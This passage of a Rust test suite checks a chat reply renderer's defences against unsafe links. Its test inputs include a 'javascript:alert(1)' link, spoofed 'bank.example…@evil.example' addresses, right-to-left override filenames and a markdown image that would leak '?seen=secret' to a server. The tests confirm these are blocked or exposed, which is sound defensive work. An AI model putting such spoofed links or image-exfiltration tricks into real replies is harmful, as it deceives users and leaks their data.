  for language in ["sh", "powershell", "r\\u{200B}ust", "Code"] {
    let many = texts.split(' ').filter(|text| *text == language).count();
    assert_eq!(many, if language == "sh" { 2 } else { 1 }, "{language} in {texts:?}");
  }
}

#[test]
fn replies_put_no_language_into_what_is_copied() {
  let mut shown = reply("");
  for (written, read) in [
    (
      "Run\n\n```sh\nnpm test\n```\n\nor\n\n```powershell\nnpm test\n```\n\nand wait",
      "Run\nnpm test\nor\nnpm test\nand wait",
    ),
    (
      "- Here\n  ```sh\n  npm test\n  ```\n- There\n  ~~~powershell title=x\n  npm test\n  ~~~",
      "- Here\nnpm test\n- There\nnpm test",
    ),
  ] {
    shown.write(written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
    let texts = shown.screen.text("reply");
    assert_eq!(texts.matches("sh, powershell").count(), 2, "{texts}");
  }
}

#[test]
fn replies_offer_no_page_beside_where_there_is_no_room_for_it() {
  let mut shown = among("[a](https://a.example/) [b](https://b.example/)", false, |ctx| {
    ctx.provide(NoPagesBeside);
  });
  for _ in 0..2 {
    shown.screen.key("Tab");
    shown.screen.key("Enter");
  }
  assert_eq!(shown.pressed(), ["https://a.example/", "https://b.example/"]);
}

#[test]
fn replies_say_what_was_pressed() {
  let mut shown = reply(
    "[a](https://a.example/b?c=1#d) [b](HTTP://B.example) [c](src/csv.rs:12:5) [d](E:/code/my%20file.rs#L3) \
     [e](/etc/hosts) [f][later] [no](ms-settings:privacy) [no](javascript:alert(1)) [no](file:///C:/x.exe) \
     [no](//server/share) [no](\\\\\\\\server\\\\share) [no](../../x) [no](#top) [no](mailto:a@b.example) \
     <a@b.example>\n\n[later]: README.md\n",
  );
  for _ in 0..8 {
    shown.screen.key("Tab");
    shown.screen.key("Enter");
  }
  let pressed = [
    "https://a.example/b?c=1#d",
    "beside https://a.example/b?c=1#d",
    "http://b.example/",
    "beside http://b.example/",
    "file src/csv.rs",
    "file E:/code/my file.rs",
    "file /etc/hosts",
    "file README.md",
  ];
  assert_eq!(shown.pressed(), pressed);
  shown.screen.key("Tab");
  shown.screen.key("Enter");
  assert_eq!(
    shown.pressed()[8..],
    pressed[..1],
    "the others are no stop of Tab, so that it begins again"
  );
  shown.write("[no](ms-settings:privacy)", false);
  shown.screen.click_at(5.0, 10.0, MouseButton::Left, 1);
  assert_eq!(shown.pressed().len(), 9);
  shown.write("[yes](docs/tools.md)", false);
  shown.screen.click_at(5.0, 10.0, MouseButton::Left, 1);
  assert_eq!(shown.pressed().last().unwrap(), "file docs/tools.md");
  let browser = shown.screen.backstage.shown();
  assert!(
    browser.is_empty(),
    "whoever shows the reply opens it, not lurq: {browser:?}"
  );
}

#[test]
fn replies_show_where_a_link_leads() {
  let mut shown = reply("");
  for (link, leads) in [
    (
      "[docs.rs](https://user@evil.example/docs.rs)",
      "https://user@evil.example/docs.rs",
    ),
    ("[docs](https://xn--e1afmkfd.example)", "https://xn--e1afmkfd.example/"),
    ("[docs](https://пример.example)", "https://xn--e1afmkfd.example/"),
    ("[parser](src/csv.rs:12)", "src/csv.rs:12"),
    ("[settings](ms-settings:privacy)", "ms-settings:privacy"),
    ("[x](a\u{202e}b.rs)", "a\\u{202E}b.rs"),
  ] {
    shown.write(link, false);
    assert!(!shown.screen.shows(leads), "{link}");
    shown.screen.click_at(5.0, 10.0, MouseButton::Left, 0);
    shown.screen.wait(Duration::from_secs(1));
    assert!(shown.screen.shows(leads), "{link}: {}", shown.screen.texts());
    shown.screen.leave();
    shown.screen.settle();
  }
}

#[test]
fn replies_make_links_of_addresses() {
  let mut shown = reply("");
  for (text, addresses) in [
    ("See https://docs.rs/csv.", &["https://docs.rs/csv"][..]),
    (
      "https://a.example/__init__.py?x=1&amp;y=2, more",
      &["https://a.example/__init__.py?x=1&y=2"],
    ),
    (
      "(https://en.example/a_(b)) and **https://c.example/d**",
      &["https://en.example/a_(b)", "https://c.example/d"],
    ),
    (
      "| https://a.example/b|c |\n|---|---|\n| x | y |",
      &["https://a.example/b"],
    ),
    (
      "**Link:**https://a.example/__init__/a_b_c.\n12. <https://a.example/__init__>",
      &["https://a.example/__init__/a_b_c", "https://a.example/__init__"],
    ),
    ("请看https://a.example/路。然后", &["https://a.example/%E8%B7%AF"]),
    (
      "“https://a.example/b” ‘https://a.example/c’",
      &["https://a.example/b", "https://a.example/c"],
    ),
    (
      "`https://a.example` xhttps://a.example ftp://a.example https:// http://",
      &[],
    ),
    ("```\nhttps://a.example\n```\n\n<a href=\"https://a.example\">", &[]),
    (
      "[https://good.example](https://evil.example)",
      &["https://evil.example/"],
    ),
  ] {
    shown.pressed.lock().unwrap().clear();
    shown.write(text, false);
    for _ in 0..6 {
      shown.screen.key("Tab");
      shown.screen.key("Enter");
    }
    let mut pressed = shown.pressed();
    pressed.retain(|pressed| !pressed.starts_with("beside "));
    pressed.dedup();
    pressed.truncate(addresses.len().max(1));
    assert_eq!(pressed, addresses, "of {text:?}");
    let marks = shown.screen.texts();
    assert!(!marks.contains("**") && !marks.contains("&amp;"), "{marks}");
  }
}

#[test]
fn replies_ask_no_server_for_a_picture() {
  let server = TcpListener::bind("127.0.0.1:0").unwrap();
  server.set_nonblocking(true).unwrap();
  let port = server.local_addr().unwrap().port();
  let picture = format!("![A *map* `of` <it>](http://127.0.0.1:{port}/map.png?seen=secret)");
  let mut shown = reply(&format!(
    "Look: {picture}\n\n{picture}\n\n[![linked](http://127.0.0.1:{port}/b.png)](https://a.example)\n\n![][map]\n\n[map]: \
     http://127.0.0.1:{port}/c.png\n"
  ));
  shown.screen.settle();
  assert_eq!(
    shown.all_copied(),
    "Look: A map of <it>\nA map of <it>\nlinked\nPicture"
  );
  let asked = server.accept();
  assert!(matches!(asked, Err(error) if error.kind() == ErrorKind::WouldBlock));
}

#[test]
fn replies_open_no_file_for_a_picture() {
  let name = format!("simpleharness-picture-{}", process::id());
  let name = match cfg!(windows) {
    true => format!("//./pipe/{name}"),
    false => std::env::temp_dir().join(name).display().to_string(),
  };
  let mut shown = reply("");
  let runtime = shown.screen.backstage.runtime();
  let _within = runtime.enter();
  let file = Pipe::new(&name);
  let picture = format!("![x]({name})");
  let tag = format!("<img src=\"{name}\">");
  for (written, read) in [
    (picture.clone(), "x".to_owned()),
    (tag.clone(), tag.clone()),
    (format!("<b>\n{picture}\n{tag}\n</b>"), format!("<b>\nx\n{tag}\n</b>")),
    (format!("[^1]: ~~~\n    {picture}\n    ~~~"), picture.clone()),
    (format!("[^1]: ~~~\n    {tag}\n    ~~~"), tag.clone()),
    (format!("[^1]: ~~~\n  {picture}"), "x".to_owned()),
    (
      format!("[^1]: ~~~\n\t{picture}\n\t{tag}\n\t~~~"),
      format!("{picture}\n{tag}"),
    ),
    (format!("$a {picture} b$ {picture}"), "$a x b$ x".to_owned()),
    ("![x](https://a.example/(c )".to_owned(), "x".to_owned()),
  ] {
    shown.write(&written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
  }
  assert!(!runtime.block_on(file.is_opened()), "somebody has opened it");
}

/// Whoever opens it has to wait for the other side, so that is noticed.
#[cfg(windows)]
struct Pipe(tokio::net::windows::named_pipe::NamedPipeServer);

#[cfg(windows)]
impl Pipe {
  fn new(name: &str) -> Self {
    let pipe = tokio::net::windows::named_pipe::ServerOptions::new().create(name);
    Self(pipe.unwrap())
  }

  async fn is_opened(&self) -> bool {
    let connected = tokio::time::timeout(Duration::from_millis(100), self.0.connect());
    connected.await.is_ok()
  }
}

#[cfg(not(windows))]
struct Pipe(std::path::PathBuf);

#[cfg(not(windows))]
impl Drop for Pipe {
  fn drop(&mut self) {
    let _ = std::fs::remove_file(&self.0);
  }
}

#[cfg(not(windows))]
impl Pipe {
  fn new(name: &str) -> Self {
    let made = std::process::Command::new("mkfifo").arg(name).status();
    assert!(made.unwrap().success());
    Self(name.into())
  }

  async fn is_opened(&self) -> bool {
    tokio::time::sleep(Duration::from_millis(100)).await;
    // Without a reader the system refuses it.
    tokio::net::unix::pipe::OpenOptions::new().open_sender(&self.0).is_ok()
  }
}

fn long(times: usize) -> String {
  let part = "Some **bold** words about `code`, [docs] and a note[^1], which are long enough to go on in a second row \
              of the chat.\n\n- a list\n- of two\n\n```rust\nlet x = 1;\n\nlet y = 2;\n```\n\n| A | B |\n|---|---|\n\
              | 1 | https://docs.rs |\n\nIt finds:\n3. one row\n4. another\n---\nmore\n\n";
  part.repeat(times) + "[docs]: https://docs.rs/x\n\n[^1]: What the note says.\n"
}

#[test]
fn replies_are_the_same_at_once_and_piece_by_piece() {
  let text = long(40);
  let mut grown = growing("", true);
  let mut at = 0;
  while at < text.len() {
    at = (at + 977).min(text.len());
    grown.text.set((text[..at].to_owned(), true));
    grown.screen.turn();
  }
  grown.write(&text, false);
  let mut shown = reply(&text);
  let whole = shown.all_copied();
  assert_eq!(grown.all_copied(), whole);
  assert_eq!(whole.matches("Some bold words about code, docs and a note").count(), 40);
  assert_eq!(whole.matches("It finds:\n3. one row\n4. another").count(), 40);
  assert_eq!(whole.matches("What the note says.").count(), 1);
  assert_eq!(grown.screen.ids("reply-code-39"), shown.screen.ids("reply-code-39"));
  shown.screen.key("Tab");
  shown.screen.key("Enter");
  assert_eq!(shown.pressed(), ["https://docs.rs/x"], "the address stands at the end");
}

#[test]
fn replies_read_what_begins_below_a_long_text_as_they_do_at_once() {
  let above = "It goes on ".repeat(300);
  let ends = |shown: &mut Shown| {
    let copied = shown.all_copied();
    let end = copied.trim_start_matches("It goes on ").to_owned();
    (end, shown.screen.bounds("reply").height)
  };
  for below in [
    "    7. a\n    8. b",
    "--\nmore",
    "    a | b\n    ---|---\n    c | d",
    "    - a.rs\n    - b.rs",
    "**Shell**\n3. a\n4. b\n---\nmore",
    "\n**Shell**\n3. a\n4. b\n---",
    CODE_WITH_AN_EMPTY_LINE_FAR_IN,
    CODE_WITH_LESS_ROOM_THAN_ITS_FENCE,
    "    a | b\n    ---|---\n    c | d\n\n    So it is.",
  ] {
    let text = format!("{above}\n{below}\n\nend");
    let mut grown = growing(&above, true);
    for at in above.len()..text.len() {
      grown.text.set((text[..at].to_owned(), true));
      grown.screen.turn();
    }
    grown.write(&text, false);
    assert_eq!(ends(&mut grown), ends(&mut reply(&text)), "{below}");
  }
}

#[test]
fn replies_of_200_kb_are_built_once() {
  let mut text = long(1000);
  assert!(text.len() > 200_000);
  let mut shown = growing(&text, true);
  shown.screen.settle();
  text += "One more";
  let renders = shown.screen.renders(|screen| {
    shown.text.set((text.clone(), true));
    screen.settle();
  });
  assert!(renders["Markdown"] <= 2, "{renders:?}");
  assert!(!renders.contains_key("LinesText"), "{renders:?}");
}

#[test]
fn replies_of_one_long_code_grow_at_its_end() {
  let mut text = String::from("```rust\n") + &"let some_name = another(name);\n".repeat(7000);
  let mut shown = growing(&text, true);
  shown.screen.settle();
  text += "let last";
  let renders = shown.screen.renders(|screen| {
    shown.text.set((text.clone(), true));
    screen.settle();
  });
  assert_eq!(renders["LinesText"], 1, "{renders:?}");
  assert!(shown.screen.shows("let last"));
}

#[test]
fn replies_are_not_rendered_for_nothing() {
  let mut shown = reply(GROWS);
  let renders = shown.screen.renders(|screen| {
    shown.text.set((GROWS.to_owned(), false));
    screen.settle();
  });
  assert!(!renders.contains_key("ReplyText"), "{renders:?}");
}

fn call(sent: &str, back: Option<&str>) -> Sent {
  Sent {
    sent: Arc::new(sent.parse().unwrap()),
    back: back.map(|text| {
      Arc::new(ToolAnswer {
        text: text.to_owned(),
        images: Vec::new(),
        failed: false,
      })
    }),
  }
}

fn called(of: Sent) -> (Screen, Signal<Sent>) {
  let of = Signal::new(of);
  let screen = Screen::of(SIZE, {
    let of = of.clone();
    move |_| scroll(sent("call", of.get())).height(Dimension::Pct(100.0)).into()
  });
  (screen, of)
}

#[test]
fn replies_show_what_a_tool_was_sent_and_what_came_back() {
  let (mut screen, of) = called(call(r#"{"title":"Import stops","labels":["bug",{}]}"#, None));
  let sent = screen.text("call-sent");
  let read = "{\n  \"title\": \"Import stops\",\n  \"labels\": [\n    \"bug\",\n    {}\n  ]\n}";
  assert!(sent.contains(read), "{sent}");
  assert!(!screen.is_there("call-back"));

  let back = r#"{"url":"https://a.example","id":12345678901234567890123,"text":"a \"b\": {c,\\"}"#;
  of.set(call(r#"{"title":"Import stops","labels":["bug",{}]}"#, Some(back)));
  screen.settle();
  let read = "{\n  \"url\": \"https://a.example\",\n  \"id\": 12345678901234567890123,\n  \"text\": \"a \\\"b\\\": \
              {c,\\\\\"\n}";
  assert!(screen.text("call-back").contains(read), "{}", screen.text("call-back"));
  let (above, below) = (screen.bounds("call-sent"), screen.bounds("call-back"));
  assert_eq!(below.y - above.y - above.height, 8.0);

  screen.click("call-back-copy");
  assert_eq!(screen.copied().as_deref(), Some(read));
  assert_eq!(screen.label("call-back-copy"), "Copied");
}

#[test]
fn replies_copy_a_command_with_the_space_at_its_end() {
  for (given, copied) in [("ls my\\ ", "ls my\\ "), ("cd a\r\nls \\ \r\n\n", "cd a\nls \\ ")] {
    let mut screen = Screen::of((600, 400), move |_| command("ran", given));
    screen.click("ran-copy");
    assert_eq!(screen.copied().as_deref(), Some(copied));
  }
}

#[test]
fn replies_show_the_beginning_of_a_long_answer() {
  let files: Vec<_> = (1..=1500).map(|number| format!("ferries-{number}.csv")).collect();
  let cut = "[This is the first 100 KB of 195 KB. The rest is not shown; ask for less at once.]";
  let answer = format!("{}\n\n{cut}", files.join("\n"));
  let (mut screen, of) = called(call("{}", Some(&answer)));
  assert!(screen.text("call-sent").contains("Nothing"));
  assert!(!screen.is_there("call-sent-copy"), "there is nothing to copy");
  assert!(screen.shows("ferries-12.csv") && !screen.shows("ferries-13.csv"));
  assert!(screen.shows(cut), "what was cut is said at once");
  screen.click("call-back-copy");
  assert_eq!(screen.copied().as_deref(), Some(&*answer));

  assert_eq!(screen.label("call-back-more"), "Show more");
  screen.click("call-back-more");
  assert!(screen.shows("ferries-1000.csv") && !screen.shows("ferries-1500.csv"));
  screen.click("call-back-more");
  assert!(screen.shows("ferries-1500.csv"));
  assert_eq!(screen.texts().matches(cut).count(), 1);
  assert_eq!(screen.label("call-back-more"), "Show less");
  screen.click("call-back-more");
  assert!(!screen.shows("ferries-13.csv"));

  of.set(call("{}", Some(&files[..14].join("\n"))));
  screen.settle();
  assert!(screen.shows("ferries-14.csv") && !screen.is_there("call-back-more"));
}

#[test]
fn replies_write_out_what_a_tool_gave() {
  let answer = format!("rm notes\u{202e}txt.exe\r\n{}\r\n\r\nend", "x".repeat(3000));
  let (mut screen, _) = called(call(r#"{"path":"a\u200bb"}"#, Some(&answer)));
  assert!(screen.text("call-sent").contains(r#""path": "a\u{200B}b""#));
  let back = screen.text("call-back");
  assert!(
    back.contains("rm notes\\u{202E}txt.exe\nxxx") && back.contains("xxx…"),
    "{back}"
  );
  assert!(!back.contains('\r') && !back.contains("end"));
  assert!(screen.sticks_out_of("call").is_empty());
}

#[test]
fn replies_say_how_many_pictures_came_back() {
  let picture = Image {
    media_type: "image/png".to_owned(),
    bytes: Arc::from([].as_slice()),
  };
  let mut of = call(r#"{"page":1}"#, Some(""));
  of.back = Some(Arc::new(ToolAnswer {
    text: String::new(),
    images: vec![picture.clone(), picture],
    failed: false,
  }));
  let (mut screen, _) = called(of);
  assert!(screen.text("call-back").contains("2 pictures"));
  assert!(!screen.shows("Nothing"));
}

const SMALLEST_WINDOW: (u32, u32) = (720, 480);
const WIDEST: f32 = 480.0;
const BESIDE: f32 = 8.0;
const ABOVE: f32 = 4.0;
const DIRECTIONS: [char; 2] = ['\u{200e}', '\u{200f}'];
const REST: Duration = Duration::from_secs(1);

fn leads_to(address: &str) -> Reply {
  Reply {
    id: "reply".into(),
    text: format!("[here](<{address}>)").into(),
    grows: false,
    on_press: Arc::new(|_| {}),
  }
}

fn still(theme: Theme, draws: impl Fn(&mut Ctx) -> Element + Send + Sync + 'static) -> Screen {
  let mut screen = Screen::in_theme(theme, SMALLEST_WINDOW, draws);
  screen.hold_still();
  screen
}

struct Hint {
  panel: RectCmd,
  text: String,
  inks: Vec<GlyphCmd>,
}

impl Hint {
  #[track_caller]
  fn at(screen: &mut Screen, theme: Theme, (x, y): (f32, f32)) -> Self {
    let before = screen.texts();
    screen.hover_at(x, y);
    screen.wait(REST);
    screen.rest();
    let after = screen.texts();
    let list = screen.drawn();
    let mut panels = list.rects.iter().filter(|rect| {
      rect.color == Shade::Raised.value(theme) && rect.radii[0] >= Radius::Md.px() && rect.shadow.is_none()
    });
    let panel = panels.next().unwrap_or_else(|| panic!("no hint among {after}")).clone();
    assert!(panels.next().is_none(), "two hints among {after}");
    let is_in = |glyph: &&GlyphCmd| {
      (panel.x..panel.x + panel.width).contains(&glyph.x)
        && (panel.y..panel.y + panel.height).contains(&glyph.y)
        && glyph.order > panel.order
    };
    Self {
      inks: list.glyphs.iter().filter(is_in).cloned().collect(),
      text: after.strip_prefix(&*before).unwrap_or(&after).trim_start().to_owned(),
      panel,
    }
  }

  #[track_caller]
  fn of_link(address: &str) -> Self {
    let shown = leads_to(address);
    let mut screen = still(Theme::Dark, move |_| shown.clone().into());
    Self::at(&mut screen, Theme::Dark, (5.0, 10.0))
  }

  fn lines(&self) -> Vec<&str> {
    let lines = self.text.split('\n');
    lines.map(|line| line.trim_start_matches(DIRECTIONS)).collect()
  }

  fn plain(&self) -> String {
    self.lines().concat()
  }

  fn last_line(&self) -> Vec<&GlyphCmd> {
    let bottom = self.panel.y + self.panel.height;
    let height = (self.panel.height - 2.0 * ABOVE) / self.lines().len() as f32;
    let mut line: Vec<_> = self.inks.iter().filter(|ink| ink.y > bottom - ABOVE - height).collect();
    line.sort_by(|one, other| one.x.total_cmp(&other.x));
    line
  }

  #[track_caller]
  fn is_inside(&self) {
    let RectCmd {
      x, y, width, height, ..
    } = self.panel;
    assert!(x >= 0.0 && y >= 0.0, "{x}, {y}");
    assert!(x + width <= SMALLEST_WINDOW.0 as f32 && y + height <= SMALLEST_WINDOW.1 as f32);
  }
}

fn ruler() -> impl Fn(&str) -> f32 {
  let mut app = App::new();
  theme::install(&mut app);
  move |text| app.measure_text(text, &Type::Caption.style()).width
}

#[test]
fn replies_say_a_long_address_in_lines() {
  let width = ruler();
  let is_sign = |char: char| char.is_ascii_punctuation() && !matches!(char, '.' | '%');
  for (address, ends) in [
    ("https://a.example/".to_owned() + &"%D0%9F%D1%80".repeat(20), None),
    ("https://a.example/".to_owned() + &"WMQ@".repeat(50), None),
    ("https://a.example/".to_owned() + &"il.".repeat(200), None),
    ("docs/".to_owned() + &"渡轮时刻表和港口".repeat(12) + ".md", None),
    ("docs/".to_owned() + &"מעבורת".repeat(30), None),
    (
      "https://a.example/".to_owned() + &"ferries/of-the-day/".repeat(12),
      Some(['/', '-']),
    ),
    (
      "https://a.example/?".to_owned() + &"direction=outbound&".repeat(12),
      Some(['&', '=']),
    ),
    (
      "E:/code/".to_owned() + &"winter timetable/".repeat(12),
      Some(['/', '/']),
    ),
  ] {
    let hint = Hint::of_link(&address);
    hint.is_inside();
    assert_eq!(hint.plain(), address);
    let lines = hint.lines();
    assert!((2..=8).contains(&lines.len()), "{lines:#?}");
    let widest = lines.iter().map(|line| width(line)).fold(0.0, f32::max);
    assert!(hint.panel.width <= WIDEST, "{} of {address}", hint.panel.width);
    assert!(
      (hint.panel.width - 2.0 * BESIDE - widest).abs() <= 1.0,
      "{} around {widest}",
      hint.panel.width
    );
    let last = lines.len() - 1;
    for (at, line) in lines[..last].iter().enumerate() {
      let end = line.chars().next_back().unwrap();
      match ends {
        Some(ends) => assert!(ends.contains(&end), "{line:?} of {address}"),
        None => assert!(!is_sign(end) || end == '@', "{line:?} of {address}"),
      }
      let next = lines[at + 1].chars().next().unwrap();
      if ends.is_none() {
        let more = width(&format!("{line}{next}"));
        assert!(more > WIDEST - 2.0 * BESIDE - 4.0, "{next} had room behind {line:?}");
      } else {
        assert!(width(line) > (WIDEST - 2.0 * BESIDE) * 0.7, "{line:?} of {address}");
      }
    }
  }
}

#[test]
fn replies_say_an_address_in_one_line_that_has_room_for_it() {
  let width = ruler();
  let mut address = "https://a.example/i".to_owned();
  while width(&(address.clone() + "i")) <= WIDEST - 2.0 * BESIDE {
    address += "i";
  }
  assert_eq!(Hint::of_link(&address).text, address);
  address += "i";
  assert_eq!(Hint::of_link(&address).lines().len(), 2);
}

#[test]
fn replies_part_no_letter_in_an_address() {
  let (accent, family) = ("e\u{301}", "👩\u{200d}👩\u{200d}👧");
  for (letter, times) in [(accent, 200), (family, 60)] {
    for before in ["", "i", "ii", "iii", "iiii", "iiiii"] {
      let address = format!("docs/{before}{}", letter.repeat(times));
      let hint = Hint::of_link(&address);
      assert!(hint.panel.width <= WIDEST);
      assert_eq!(hint.plain(), address);
      let lines = hint.lines();
      assert!(lines.len() > 1);
      for line in &lines[1..] {
        assert!(line.starts_with(letter), "{line:?}");
      }
    }
  }
}

#[test]
fn replies_turn_no_line_of_an_address_around() {
  let width = ruler();
  let last = Hint::of_link("plan.md");
  let last = last.last_line();
  assert_eq!(last.len(), 7);
  let mut fills_a_line = "מעבורת".to_owned();
  while width(&(fills_a_line.clone() + "ת/")) <= WIDEST - 2.0 * BESIDE {
    fills_a_line += "ת";
  }
  for (address, second) in [
    ("docs/".to_owned() + &"מעבורת".repeat(17) + "/plan.md", None),
    (fills_a_line + "/plan.md/מעבורת", Some("plan.md/מעבורת")),
  ] {
    let hint = Hint::of_link(&address);
    assert_eq!(hint.plain(), address);
    let lines = hint.lines();
    assert_eq!(lines.len(), 2);
    assert!(second.is_none_or(|second| lines[1] == second), "{lines:#?}");
    let line = hint.last_line();
    assert!(line.len() > last.len());
    let at_the_right = &line[line.len() - last.len()..];
    for (ink, alone) in at_the_right.iter().zip(&last) {
      let (x, x_alone) = (ink.x - at_the_right[0].x, alone.x - last[0].x);
      let differs = [x - x_alone, ink.width - alone.width, ink.height - alone.height];
      assert!(
        differs.iter().all(|by| by.abs() <= 1.0),
        "no plan.md at the right of {lines:#?}: {differs:?}"
      );
    }
  }
}

#[test]
fn replies_say_eight_lines_of_an_address_at_most() {
  let far = "a/".repeat(2000);
  for address in [
    format!("https://evil.example/{far}"),
    format!("https://evil.example/{}", "W".repeat(9000)),
    format!("docs/{}", "渡轮时刻表".repeat(1000)),
    format!("ms-settings:{}", "privacy".repeat(500)),
    format!("docs/e{}", "\u{301}".repeat(9000)),
  ] {
    let hint = Hint::of_link(&address);
    hint.is_inside();
    assert!(hint.panel.width <= WIDEST);
    assert_eq!(hint.lines().len(), 8);
    let begins = hint.plain();
    let begins = begins.strip_suffix('…').unwrap();
    assert!(address.starts_with(begins) && begins.chars().count() > 200, "{begins}");
  }
  let several = Hint::of_link("ms-settings:a&#10;b&#9;c");
  assert_eq!(several.text, "ms-settings:a\\u{A}b\\u{9}c");
}

#[test]
fn replies_always_name_the_server_of_an_address() {
  let label = "m".repeat(63);
  let longest = format!("{label}.{label}.{label}.{}", "m".repeat(61));
  assert_eq!(longest.len(), 253);
  let far = "a/".repeat(2000);
  for (address, begins) in [
    (
      format!("https://bank.example:{}@evil.example/{far}", "x".repeat(3000)),
      "https://…@evil.example/a/",
    ),
    (
      format!("https://bank.example:{}@evil.example", "x".repeat(3000)),
      "https://…@evil.example/",
    ),
    (
      format!("ftp://bank.example:{}@evil.example/{far}", "x".repeat(3000)),
      "ftp://…@evil.example/a/",
    ),
    (
      format!("https://{}@{longest}:65535/{far}", "x".repeat(3000)),
      &format!("https://…@{longest}:65535/"),
    ),
    (format!("https://{longest}/{far}"), &format!("https://{longest}/")),
    (format!("https://{}evil.example/{far}", "m.".repeat(2000)), "https://…"),
  ] {
    let hint = Hint::of_link(&address);
    hint.is_inside();
    assert!(hint.panel.width <= WIDEST && hint.lines().len() <= 8);
    let says = hint.plain();
    assert!(says.starts_with(begins), "{says}");
    assert_eq!(
      says.ends_with('…'),
      address.ends_with(&far),
      "only what is cut ends so: {says}"
    );
    if !address.contains(&longest) {
      assert!(says.contains("evil.example/"), "{says}");
    }
  }
  let short = format!("https://bank.example:{}@evil.example/", "x".repeat(300));
  assert_eq!(Hint::of_link(&short).plain(), short, "all of it has room");
}

#[test]
fn replies_do_not_cover_a_link_of_one_line_with_where_it_leads() {
  let address = format!("docs/{}", "a/".repeat(2000));
  for from_left in [0.0, 300.0, 680.0] {
    for from_top in [0.0, 150.0, 230.0, 310.0, 459.0] {
      let shown = leads_to(&address);
      let mut screen = still(Theme::Dark, move |_| {
        let row = Row::new()
          .child(Row::new().width(from_left).flex_shrink(0.0))
          .child(Column::new().width(40.0).flex_shrink(0.0).child(shown.clone()));
        let above = Row::new().height(from_top).flex_shrink(0.0);
        Column::new().child(above).child(row).into()
      });
      let link = screen.bounds("reply");
      let hint = Hint::at(&mut screen, Theme::Dark, (link.x + 5.0, link.y + 10.0));
      hint.is_inside();
      assert_eq!(hint.lines().len(), 8);
      let (top, bottom) = (hint.panel.y, hint.panel.y + hint.panel.height);
      assert!(
        bottom <= link.y || top >= link.y + link.height,
        "from {top} to {bottom} over {link:?}"
      );
    }
  }
}

#[test]
fn replies_show_where_a_link_leads_as_every_other_hint_looks() {
  let shape = |hint: &Hint| {
    let mut inks: Vec<_> = hint.inks.iter().collect();
    inks.sort_by(|one, other| one.x.total_cmp(&other.x));
    let left = inks[0].x;
    let letters: Vec<_> = inks
      .iter()
      .map(|ink| (ink.x - left, ink.width, ink.height, ink.color))
      .collect();
    (left - hint.panel.x, letters)
  };
  let look = |hint: &Hint| {
    let RectCmd {
      color,
      radii,
      stroke,
      stroke_color,
      ..
    } = hint.panel;
    (color, radii, stroke, stroke_color)
  };
  for theme in [Theme::Dark, Theme::Light] {
    let says = "docs/timetables.md";
    let hint = |draws: fn(&mut Ctx) -> Element| Hint::at(&mut still(theme, draws), theme, (5.0, 10.0));
    let link = hint(|_| leads_to("docs/timetables.md").into());
    let other = hint(|ctx| tip("docs/timetables.md").mount(ctx, Row::new().child(Text::new("here"))));
    assert_eq!((&*link.text, &*other.text), (says, says));
    assert_eq!(look(&link), look(&other));
    assert_eq!(shape(&link), shape(&other));
    assert_eq!(link.panel.width, other.panel.width);
  }
}

#[test]
fn replies_and_all_other_hints_keep_to_their_width() {
  let (path, percent, capitals, chinese) = (
    "E:/code/".to_owned() + &"winter-timetable/".repeat(14),
    "https://a.example/".to_owned() + &"%D0%9F%D1%80".repeat(18),
    "W".repeat(250),
    "渡轮时刻表".repeat(50),
  );
  let far = path.repeat(4);
  let did = |word: Word| step("did", State::Done { after: None }, "Did").about([word]).into();
  type Draws = Arc<dyn Fn(&mut Ctx, &str) -> Element + Send + Sync>;
  let hints: [(&str, f32, Draws); 6] = [
    (
      "a row that is cut",
      320.0,
      Arc::new(|_, says| cut(says, Type::Label).into()),
    ),
    (
      "the model",
      320.0,
      Arc::new(|ctx, says| agent_picker("Ollama", says, false).mount(ctx)),
    ),
    (
      "a button that is cut",
      320.0,
      Arc::new(|ctx, says| quiet(says).tooltip_when_cut(true).mount(ctx)),
    ),
    (
      "a picture",
      320.0,
      Arc::new(|ctx, says| tip(says).mount(ctx, Row::new().child(Text::new("timetable.png")))),
    ),
    (
      "a command",
      WIDEST,
      Arc::new(move |_, says| did(Word::Code(says.to_owned()))),
    ),
    (
      "a file",
      WIDEST,
      Arc::new(move |_, says| did(Word::Link(says.to_owned()))),
    ),
  ];
  for (what, widest, draws) in hints {
    for says in [&path, &percent, &capitals, &chinese, &far] {
      let hint = {
        let (draws, says) = (draws.clone(), says.clone());
        let mut screen = still(Theme::Dark, move |ctx| {
          Row::new().width(200.0).child(draws(ctx, &says)).into()
        });
        Hint::at(&mut screen, Theme::Dark, (60.0, 10.0))
      };
      assert!(hint.panel.width <= widest, "{} for {what}: {says}", hint.panel.width);
      assert!(hint.panel.width > widest / 2.0, "{what} is hardly there");
      let ends = hint.inks.iter().map(|ink| ink.x + ink.width).fold(0.0, f32::max);
      assert!(
        ends <= hint.panel.x + hint.panel.width,
        "{what} runs out of its hint: {says}"
      );
    }
  }
}

#[test]
fn replies_have_links_from_which_the_wheel_does_nothing() {
  let pressed: Arc<Mutex<Vec<String>>> = Arc::default();
  let text = format!(
    "[docs](docs/tools.md)\n\n```sh\nls\n```\n\n{}",
    "Read it.\n\n".repeat(80)
  );
  let mut screen = Screen::of((800, 400), {
    let (text, pressed) = (Arc::<str>::from(text), pressed.clone());
    let on_press: Arc<dyn Fn(Pressed) + Send + Sync> = Arc::new(move |on| {
      if let Pressed::File(path) = on {
        pressed.lock().unwrap().push(path.to_string());
      }
    });
    move |_| {
      let reply = Reply {
        id: "reply".into(),
        text: text.clone(),
        grows: false,
        on_press: on_press.clone(),
      };
      scroll(reply).height(Dimension::Pct(100.0)).into()
    }
  });
  screen.settle();
  let stood = screen.bounds("reply");
  screen.press_wheel_at(10.0, 10.0);
  screen.pull(0.0, 100.0);
  assert!(!screen.is_pulled(), "the link has the press for itself");
  screen.release_wheel();
  screen.click_at(10.0, 10.0, MouseButton::Middle, 1);
  assert_eq!(pressed.lock().unwrap().as_slice(), [""; 0]);
  assert_eq!(screen.bounds("reply"), stood);
  screen.click_at(10.0, 10.0, MouseButton::Left, 1);
  assert_eq!(pressed.lock().unwrap().as_slice(), ["docs/tools.md"]);

  let code = screen.bounds("reply-code-0-copy");
  screen.press_wheel_at(code.x - 100.0, code.y + code.height);
  screen.pull(0.0, 100.0);
  screen.turn();
  assert!(screen.bounds("reply").y < stood.y, "code goes with the reply");
  screen.release_wheel();
}

#[test]
fn replies_have_a_sign_behind_each_address_that_opens_elsewhere() {
  let forms = [
    ("At https://ferries.example/a?b=1&c=$2 now", 1),
    ("At [the page](https://ferries.example/(a)) now", 1),
    ("At **[the page](https://ferries.example)**", 1),
